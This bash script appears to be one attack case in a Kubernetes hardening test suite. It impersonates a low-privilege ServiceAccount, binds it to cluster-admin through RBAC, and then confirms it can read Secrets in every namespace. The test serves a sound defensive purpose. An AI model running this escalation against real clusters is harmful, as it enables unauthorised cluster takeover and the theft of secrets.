#!/usr/bin/env bash
# Attack 03: a low-privilege ServiceAccount (dev-user) creates a binding to cluster-admin.
# Privilege escalation through RBAC itself. Baseline: dev-user holds "*" on RBAC objects, which includes
# the bind verb, so the API server lets it grant a role it does not hold. Hardened: it may not create bindings.
set -euo pipefail
# shellcheck source=lib.sh
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"
attack_init 03 rbac-escalation

IDENTITY="system:serviceaccount:${NAMESPACE}:dev-user"
BINDING=kubeshield-attack-03

cleanup() {
  kubectl delete clusterrolebinding "${BINDING}" --ignore-not-found >/dev/null
}
ATTACK_CLEANUP=cleanup
cleanup   # a leftover from an interrupted run would make "create" fail with AlreadyExists

# The attempt, as dev-user. "--as" makes the API server evaluate the request as that identity.
rc=0
out="$(kubectl --as="${IDENTITY}" create clusterrolebinding "${BINDING}" \
  --clusterrole=cluster-admin --serviceaccount="${NAMESPACE}:dev-user" 2>&1)" || rc=$?

classify "${rc}" "${out}" 'clusterrolebinding.*created' "$(forbidden_regex "${IDENTITY}")"

# Creating the object is not the goal; being cluster-admin is. Confirm the new power works.
# The authorizer learns about a new binding within a moment, so retry briefly.
if [[ "${VERDICT}" == ALLOWED ]]; then
  powers=no
  for _ in 1 2 3 4 5 6 7 8 9 10; do
    powers="$(kubectl --as="${IDENTITY}" auth can-i get secrets --all-namespaces 2>/dev/null || true)"
    [[ "${powers}" == yes ]] && break
    sleep 1
  done
  if [[ "${powers}" == yes ]]; then
    EVIDENCE="${EVIDENCE}; dev-user can now read Secrets in all namespaces"
  else
    VERDICT=ERROR
    EVIDENCE="binding was created but dev-user did not gain cluster-admin powers within 10s"
  fi
fi
finish
